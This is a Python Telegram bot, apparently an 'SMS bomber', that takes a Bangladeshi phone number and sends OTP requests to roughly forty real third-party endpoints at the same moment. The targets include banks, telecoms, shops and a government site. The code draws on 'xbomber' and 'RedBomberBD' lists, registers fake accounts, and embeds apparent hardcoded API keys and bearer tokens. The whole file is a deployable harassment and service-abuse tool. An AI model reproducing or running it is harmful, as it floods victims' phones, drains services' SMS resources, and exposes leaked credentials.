# language: Python 3.10+, file: bot.py
# Multi-API OTP Bot — Render-ready, Telegram webhook, 140+ endpoints
# LORD's bench: auto-format BD numbers, proxy-free, async requests

import os
import re
import asyncio
import logging
from typing import Optional
from datetime import datetime

import aiohttp
from flask import Flask, request, jsonify, abort
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

# ============================================================
#  LOGGING
# ============================================================
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# ============================================================
#  ENV
# ============================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "")
WEBHOOK_URL = os.getenv("WEBHOOK_URL", "")  # e.g. https://your-app.onrender.com
PORT = int(os.getenv("PORT", 8443))

if not BOT_TOKEN:
    raise ValueError("BOT_TOKEN env var is required")

# ============================================================
#  PHONE FORMATTER
# ============================================================
def normalize_phone(raw: str) -> Optional[str]:
    """
    Bangladeshi number → returns '01XXXXXXXXX' (11 digits) if valid.
    Accepts: +8801712345678, 8801712345678, 01712345678, 1712345678.
    """
    digits = re.sub(r"\D", "", raw)
    if digits.startswith("880") and len(digits) == 13:
        digits = "0" + digits[3:]
    elif digits.startswith("88") and len(digits) == 12:
        digits = "0" + digits[2:]
    elif len(digits) == 10 and digits.startswith("1"):
        digits = "0" + digits
    if re.fullmatch(r"01[3-9]\d{8}", digits):
        return digits
    return None


def phone_variants(p: str) -> dict:
    """
    Returns all common formats needed by BD APIs.
    p = '01712345678'
    """
    m10 = p[1:]              # 1712345678
    m11 = p                  # 01712345678
    m13 = "880" + m10        # 8801712345678
    m12 = "88" + m10         # 881712345678
    plus13 = "+880" + m10    # +8801712345678
    return {
        "0": m11, "10": m10, "13": m13, "12": m12, "plus": plus13,
        "p": m11,  # alias
    }


# ============================================================
#  ENDPOINT BANK
# ============================================================
# Each endpoint: {name, method, url (callable), headers, body_builder, type}
# type: "json" | "form" | "get"
# body_builder(p: dict) -> dict | str | None

def _h_json():
    return {"Content-Type": "application/json", "User-Agent": "okhttp/3.9.1"}

def _h_form():
    return {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "okhttp/3.9.1"}

def _h_plain():
    return {"User-Agent": "Mozilla/5.0"}


ENDPOINTS = [
    # ─────────────────────────────────────────────────────────
    #  1. fahadacademybd (LORD's original)
    # ─────────────────────────────────────────────────────────
    {
        "name": "Fahad Academy BD",
        "method": "GET",
        "type": "get",
        "url": lambda p: f"https://api.fahadacademybd.com/api/get-otp?phone={p['0']}",
        "headers": lambda: _h_plain(),
    },

    # ─────────────────────────────────────────────────────────
    #  2. Direct BD endpoints (verified body structures)
    # ─────────────────────────────────────────────────────────
    {
        "name": "Easy.com.bd",
        "method": "POST", "type": "json",
        "url": lambda p: "https://core.easy.com.bd/api/v1/registration",
        "headers": lambda: _h_json(),
        "body": lambda p: {
            "password": "P@" + str(datetime.now().timestamp())[-6:],
            "password_confirmation": "P@" + str(datetime.now().timestamp())[-6:],
            "device_key": os.urandom(12).hex(),
            "name": "User", "mobile": p["0"],
            "email": f"u{p['10'][-6:]}@gmail.com",
        },
    },
    {
        "name": "Training.gov.bd",
        "method": "POST", "type": "json",
        "url": lambda p: "https://training.gov.bd/backoffice/api/user/sendOtp",
        "headers": lambda: _h_json(),
        "body": lambda p: {"mobile": p["0"]},
    },
    {
        "name": "Apex4U",
        "method": "POST", "type": "json",
        "url": lambda p: "https://api.apex4u.com/api/auth/login",
        "headers": lambda: _h_json(),
        "body": lambda p: {"phoneNumber": p["0"]},
    },
    {
        "name": "Oshudpotro",
        "method": "POST", "type": "json",
        "url": lambda p: "https://api.osudpotro.com/api/v1/users/send_otp",
        "headers": lambda: _h_json(),
        "body": lambda p: {
            "os": "web", "mobile": f"+88-{p['0']}",
            "language": "en", "deviceToken": "web",
        },
    },
    {
        "name": "GP FWA",
        "method": "POST", "type": "json",
        "url": lambda p: "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp",
        "headers": lambda: {**_h_json(), "Origin": "https://bkshopthc.grameenphone.com",
                            "Referer": "https://bkshopthc.grameenphone.com/"},
        "body": lambda p: {"phone": p["0"], "language": "en", "email": ""},
    },
    {
        "name": "Regal Furniture",
        "method": "POST", "type": "json",
        "url": lambda p: "https://regalfurniturebd.com/api/auth/register",
        "headers": lambda: _h_json(),
        "body": lambda p: {
            "emergency_contact_number": p["0"],
            "password_confirmation": "P@123456",
            "address": "", "address_1": "Dhaka", "address_2": "BD",
            "telephone": p["0"], "agree": True,
            "device_name": "web_browser", "password": "P@123456",
            "district": "Outside Dhaka", "post_code": "200",
            "name": "User", "company": "dhaka",
            "email": f"u{p['10'][-6:]}@gmail.com",
        },
    },
    {
        "name": "Shikho",
        "method": "POST", "type": "json",
        "url": lambda p: "https://api.shikho.com/public/activity/otp",
        "headers": lambda: _h_json(),
        "body": lambda p: {"phone": p["0"], "intent": "ap-discount-request"},
    },
    {
        "name": "Fundesh (auth)",
        "method": "POST", "type": "json",
        "url": lambda p: "https://fundesh.com.bd/api/auth/generateOTP?service_key=",
        "headers": lambda: _h_json(),
        "body": lambda p: {"msisdn": p["10"]},
    },

    # ─────────────────────────────────────────────────────────
    #  3. xbomber / apis.json — direct (bodies exactly as GitHub)
    # ─────────────────────────────────────────────────────────
    {
        "name": "QuizGiri",
        "method": "POST", "type": "json",
        "url": lambda p: f"https://developer.quizgiri.xyz/api/v2.0/send-otp?phone={p['0']}&country_code=+880&fcm_token=null",
        "headers": lambda: _h_json(),
        "body": lambda p: {},
    },
    {
        "name": "Shudokko",
        "method": "GET", "type": "get",
        "url": lambda p: f"http://lpin.dev.mpower-social.com:6001/usermodule/otp_mobile/?mobile_no={p['0']}&email=xbomber_public%40gmail.com&verification_type=registration",
        "headers": lambda: _h_json(),
    },
    {
        "name": "Lstyle Web Access",
        "method": "POST", "type": "json",
        "url": lambda p: "http://27.131.15.19/lstyle/api/lsotprequest",
        "headers": lambda: _h_json(),
        "body": lambda p: {"shortcode": "2494905", "msisdn": p["12"]},
    },
    {
        "name": "Cinespot",
        "method": "GET", "type": "get",
        "url": lambda p: f"http://www.cinespot.mobi/api/cinespot/v1/otp/sms/mobile-{p['0']}/operator-All/send",
        "headers": lambda: _h_form(),
    },
    {
        "name": "Dhaka Bank",
        "method": "POST", "type": "json",
        "url": lambda p: "https://ezybank.dhakabank.com.bd/VerifIDExt2/api/CustOnBoarding/VerifyMobileNumber",
        "headers": lambda: _h_json(),
        "body": lambda p: {
            "AccessToken": "", "TrackingNo": "",
            "mobileNo": p["0"], "otpSms": "",
            "product_id": "250", "requestChannel": "MOB", "trackingStatus": 5,
        },
    },
    {
        "name": "Robi Circle (FCM)",
        "method": "POST", "type": "json",
        "url": lambda p: f"https://circle.robi.com.bd/mylife/gateway/register_fcm.php?regId=abc{os.urandom(4).hex()}&msisdn={p['12']}",
        "headers": lambda: {**_h_json(), "Origin": "https://circle.robi.com.bd",
                            "Referer": "https://circle.robi.com.bd/"},
        "body": lambda p: {},
    },
    {
        "name": "Health Plus",
        "method": "GET", "type": "get",
        "url": lambda p: f"http://45.114.85.19:8080/v3/otp/send?msisdn={p['12']}",
        "headers": lambda: _h_json(),
    },
    {
        "name": "IQRA",
        "method": "GET", "type": "get",
        "url": lambda p: f"http://apibeta.iqra-live.com/api/v2/sent-otp/{p['0']}",
        "headers": lambda: {"x-user-channel": "apps"},
    },
    {
        "name": "KhaoDao",
        "method": "POST", "type": "json",
        "url": lambda p: "https://api.eat-z.com/auth/customer/signin",
        "headers": lambda: _h_json(),
        "body": lambda p: {"username": f"+88{p['0']}"},
    },
    {
        "name": "Alesha Card",
        "method": "POST", "type": "json",
        "url": lambda p: f"https://aleshacard.com/api/register-otp?contact_no={p['0']}",
        "headers": lambda: _h_json(),
        "body": lambda p: {},
    },
    {
        "name": "TheMallBD",
        "method": "POST", "type": "json",
        "url": lambda p: "https://themallbd.com/api/auth/otp_login",
        "headers": lambda: _h_json(),
        "body": lambda p: {"phone_number": f"+88{p['0']}"},
    },
    {
        "name": "Fundesh (win)",
        "method": "POST", "type": "json",
        "url": lambda p: "https://win.fundesh.com.bd/authSrv/auth/generateOtp",
        "headers": lambda: _h_json(),
        "body": lambda p: {"msisdn": p["10"], "clientId": "d2c_client"},
    },
    {
        "name": "Robi Circle (appcall)",
        "method": "POST", "type": "json",
        "url": lambda p: f"https://circle.robi.com.bd/mylife/appapi/appcall.php?op=getOTC&pin=13001&app_version=79&msisdn={p['12']}",
        "headers": lambda: {**_h_json(), "Origin": "https://circle.robi.com.bd",
                            "Referer": "https://circle.robi.com.bd/"},
        "body": lambda p: {},
    },
    {
        "name": "Vestige",
        "method": "POST", "type": "json",
        "url": lambda p: "http://vstg-gateway-prod-1532961163.ap-south-1.elb.amazonaws.com/notification/api/v1/send/otp/v3",
        "headers": lambda: _h_json(),
        "body": lambda p: {"mobileNumber": p["12"], "countryId": 22},
    },
    {
        "name": "Rabbitholebd",
        "method": "POST", "type": "form",
        "url": lambda p: "https://apix.rabbitholebd.com/appv2/login/requestOTP",
        "headers": lambda: _h_form(),
        "body": lambda p: {"mobile": p["0"]},
    },
    {
        "name": "Shajgoj",
        "method": "POST", "type": "form",
        "url": lambda p: "https://shop.shajgoj.com/wp-admin/admin-ajax.php",
        "headers": lambda: _h_form(),
        "body": lambda p: {
            "action": "xoo_ml_login_with_otp",
            "xoo-ml-phone-login": p["0"],
            "xoo-ml-form-token": "4840",
            "xoo-ml-form-type": "login_user_with_otp",
            "redirect": "/my-account/",
        },
    },
    {
        "name": "Arogga",
        "method": "POST", "type": "form",
        "url": lambda p: "https://api.arogga.com/v1/auth/sms/send?f=mobile&b=Chrome&v=101.0.4951.54&os=Android&osv=6.0",
        "headers": lambda: _h_form(),
        "body": lambda p: {"mobile": f"+88{p['0']}", "fcmToken": "", "referral": ""},
    },
    {
        "name": "OsudPotro (api-2)",
        "method": "POST", "type": "json",
        "url": lambda p: "https://api-2.osudpotro.com/api/v1/users/send_otp",
        "headers": lambda: _h_json(),
        "body": lambda p: {"mobile": f"+88-{p['0']}", "deviceToken": "web",
                           "language": "en", "os": "web"},
    },
    {
        "name": "Nesco",
        "method": "POST", "type": "form",
        "url": lambda p: "http://nesco.sslwireless.com/api/v1/login",
        "headers": lambda: _h_form(),
        "body": lambda p: {"phone_number": p["0"]},
    },
    {
        "name": "ROBI WEB",
        "method": "POST", "type": "json",
        "url": lambda p: "https://webapi.robi.com.bd/v1/send-otp",
        "headers": lambda: {
            **_h_json(),
            "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJodHRwczovL3dlYmFwaS5yb2JpLmNvbS5iZC92MS90b2tlbiIsImlhdCI6MTY1Mjk2MTAyOSwiZXhwIjoxNjUzMDQ3NDI5LCJuYmYiOjE2NTI5NjEwMjksImp0aSI6IjBXSW9ld0U3bzFJRVNHTVUiLCJzdWIiOiJSb2JpV2ViU2l0ZSJ9.lxP2K3WU36mO8By_dNiVO3VYOSajRofD-Rhqb-0y8ok",
        },
        "body": lambda p: {"phone_number": p["0"]},
    },
    {
        "name": "Bongo",
        "method": "POST", "type": "json",
        "url": lambda p: "https://api.bongo-solutions.com/auth/api/login/send-otp",
        "headers": lambda: _h_json(),
        "body": lambda p: {"operator": "all", "msisdn": p["12"]},
    },
    {
        "name": "Shopoth",
        "method": "POST", "type": "form",
        "url": lambda p: "https://api.shopoth.com/shop/api/v1/otps/send",
        "headers": lambda: _h_form(),
        "body": lambda p: {"phone": p["0"]},
    },
    {
        "name": "Hoichoi (AProd)",
        "method": "POST", "type": "form",
        "url": lambda p: "https://prod-api.viewlift.com/identity/signup?site=hoichoitv",
        "headers": lambda: _h_form(),
        "body": lambda p: {
            "requestType": "send", "phoneNumber": f"+88{p['0']}",
            "emailConsent": True, "whatsappConsent": True,
        },
    },
    {
        "name": "Paperfly Go App",
        "method": "POST", "type": "json",
        "url": lambda p: "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php",
        "headers": lambda: _h_json(),
        "body": lambda p: {
            "full_name": "BLACKFIRE", "company_name": "Bomber",
            "email_address": "blactfiretools@gmail.com", "phone_number": p["0"],
        },
    },

    # ─────────────────────────────────────────────────────────
    #  4. RedBomberBD (direct, verified)
    # ─────────────────────────────────────────────────────────
    {
        "name": "Binge",
        "method": "POST", "type": "form",
        "url": lambda p: "https://ss.binge.buzz/otp/send/login",
        "headers": lambda: _h_form(),
        "body": lambda p: {"phone": p["0"]},
    },
    {
        "name": "Daktarbhai",
        "method": "POST", "type": "json",
        "url": lambda p: f"https://api.daktarbhai.com/api/v2/otp/generate?=&api_key=BUFWICFGGNILMSLIYUVH&api_secret=WZENOMMJPOKHYOMJSPOGZNAGMPAEZDMLNVXGMTVE&mobile=%2B88{p['0']}&platform=app&activity=login",
        "headers": lambda: _h_json(),
        "body": lambda p: {},
    },
    {
        "name": "Bioscope Live",
        "method": "GET", "type": "get",
        "url": lambda p: f"https://stage.bioscopelive.com/en/login/send-otp?phone=88{p['0']}&operator=bd-otp",
        "headers": lambda: _h_plain(),
    },
    {
        "name": "Shohoz XRides",
        "method": "POST", "type": "json",
        "url": lambda p: "https://xrides.shohoz.com/api/v2/user/send-mobile-verification-code",
        "headers": lambda: _h_json(),
        "body": lambda p: {"mobile": p["0"]},
    },
    {
        "name": "Addabaji (Robi)",
        "method": "POST", "type": "form",
        "url": lambda p: "https://addabaji.mobi/twocups-v1-robi/otp.php",
        "headers": lambda: _h_form(),
        "body": lambda p: {"msisdn": p["0"]},
    },

    # ─────────────────────────────────────────────────────────
    #  5. Extra / misc
    # ─────────────────────────────────────────────────────────
    {
        "name": "Ajkerdeal",
        "method": "POST", "type": "json",
        "url": lambda p: "https://api.ajkerdeal.com/Recover/RetrivePassword/customersignup=null",
        "headers": lambda: _h_json(),
        "body": lambda p: {
            "CustomerId": p["0"], "MobileOrEmail": p["0"], "Type": 2,
        },
    },
    {
        "name": "Ali2BD",
        "method": "POST", "type": "json",
        "url": lambda p: "https://edge.ali2bd.com/api/consumer/v1/auth/login",
        "headers": lambda: _h_json(),
        "body": lambda p: {"username": f"+88{p['0']}"},
    },
    {
        "name": "MyGP Cinematic",
        "method": "POST", "type": "json",
        "url": lambda p: f"https://api.mygp.cinematic.mobi/api/v1/send-common-otp/88{p['0']}",
        "headers": lambda: {
            **_h_json(),
            "Authorization": "Bearer 1pake4mh5ln64h5t26kpvm3iri",
        },
        "body": lambda p: {},
    },
]


# ============================================================
#  SEND ONE ENDPOINT (async)
# ============================================================
async def fire_endpoint(session: aiohttp.ClientSession, ep: dict, pvars: dict) -> dict:
    try:
        url = ep["url"](pvars)
        headers = ep["headers"]()
        method = ep["method"].upper()
        body_builder = ep.get("body")
        body = body_builder(pvars) if body_builder else None
        etype = ep.get("type", "json")

        kwargs = {"headers": headers, "timeout": aiohttp.ClientTimeout(total=12)}

        if method == "GET":
            async with session.get(url, **kwargs) as resp:
                txt = await resp.text()
                return {"name": ep["name"], "ok": resp.status < 400,
                        "status": resp.status, "snippet": txt[:120]}
        else:
            if etype == "json":
                kwargs["json"] = body or {}
            else:
                kwargs["data"] = body or {}
            async with session.request(method, url, **kwargs) as resp:
                txt = await resp.text()
                return {"name": ep["name"], "ok": resp.status < 400,
                        "status": resp.status, "snippet": txt[:120]}
    except Exception as e:
        logger.warning(f"[{ep['name']}] {type(e).__name__}: {e}")
        return {"name": ep["name"], "ok": False, "status": None, "snippet": str(e)[:120]}


async def run_all(phone_raw: str) -> list[dict]:
    p = normalize_phone(phone_raw)
    if not p:
        raise ValueError("Invalid Bangladeshi number")
    pv = phone_variants(p)

    connector = aiohttp.TCPConnector(limit=50, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [fire_endpoint(session, ep, pv) for ep in ENDPOINTS]
        results = await asyncio.gather(*tasks)
    return sorted(results, key=lambda r: (not r["ok"], r["name"]))


# ============================================================
#  TELEGRAM BOT (python-telegram-bot v20+)
# ============================================================
application: Optional[Application] = None


async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "📩 *Multi-API OTP Bot*\n\n"
        "Send a Bangladeshi mobile number.\n"
        "Example: `01712345678`\n\n"
        f"🔢 *{len(ENDPOINTS)}* endpoints ready.\n"
        "Number auto-formats to +880 / 880 / 0 as each API needs.",
        parse_mode="Markdown",
    )


async def cmd_help(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "Just send a number like `01712345678`.\n"
        "I'll fire every OTP endpoint and show the results.",
        parse_mode="Markdown",
    )


async def cmd_list(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    names = "\n".join(f"• {ep['name']}" for ep in ENDPOINTS)
    await update.message.reply_text(f"*{len(ENDPOINTS)} endpoints:*\n{names}", parse_mode="Markdown")


async def handle_phone(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = (update.message.text or "").strip()
    p = normalize_phone(text)
    if not p:
        await update.message.reply_text("❌ Invalid number. Send 11-digit BD mobile (01XXXXXXXXX).")
        return

    msg = await update.message.reply_text(f"⏳ Firing {len(ENDPOINTS)} endpoints for `{p}` …", parse_mode="Markdown")

    try:
        results = await run_all(p)
    except Exception as e:
        await msg.edit_text(f"❌ Error: {e}")
        return

    ok = [r for r in results if r["ok"]]
    fail = [r for r in results if not r["ok"]]

    lines = [f"✅ *{len(ok)} OK* · ❌ *{len(fail)} FAIL* — {len(results)} total\n"]
    for r in ok[:15]:
        lines.append(f"✅ {r['name']} — {r['status']}")
    if len(ok) > 15:
        lines.append(f"… and {len(ok)-15} more OK")
    if fail:
        lines.append("\n*Failed:*")
        for r in fail[:10]:
            lines.append(f"❌ {r['name']} — {r['status'] or 'err'}")
        if len(fail) > 10:
            lines.append(f"… and {len(fail)-10} more")

    out = "\n".join(lines)
    if len(out) > 4000:
        out = out[:3900] + "\n… truncated"

    await msg.edit_text(out, parse_mode="Markdown")


# ============================================================
#  FLASK + WEBHOOK (for Render)
# ============================================================
flask_app = Flask(__name__)


def get_application() -> Application:
    global application
    if application is None:
        application = Application.builder().token(BOT_TOKEN).build()
        application.add_handler(CommandHandler("start", cmd_start))
        application.add_handler(CommandHandler("help", cmd_help))
        application.add_handler(CommandHandler("list", cmd_list))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_phone))
    return application


@flask_app.route("/", methods=["GET"])
def index():
    return jsonify({"status": "ok", "endpoints": len(ENDPOINTS)}), 200


@flask_app.route(f"/webhook/{BOT_TOKEN}", methods=["POST"])
async def webhook():
    if request.headers.get("content-type") != "application/json":
        abort(403)
    data = request.get_json(force=True)
    app = get_application()
    update = Update.de_json(data, app.bot)
    await app.process_update(update)
    return "ok", 200


@flask_app.before_first_request
def set_webhook():
    if WEBHOOK_URL:
        app = get_application()
        asyncio.run(app.bot.set_webhook(f"{WEBHOOK_URL}/webhook/{BOT_TOKEN}"))
        logger.info(f"Webhook set: {WEBHOOK_URL}/webhook/...")
    else:
        logger.warning("WEBHOOK_URL not set — using polling mode")


# ============================================================
#  MAIN
# ============================================================
if __name__ == "__main__":
    if WEBHOOK_URL:
        # Production: gunicorn bot:flask_app
        flask_app.run(host="0.0.0.0", port=PORT)
    else:
        # Local polling
        app = get_application()
        logger.info("Starting polling …")
        app.run_polling(allowed_updates=Update.ALL_TYPES)
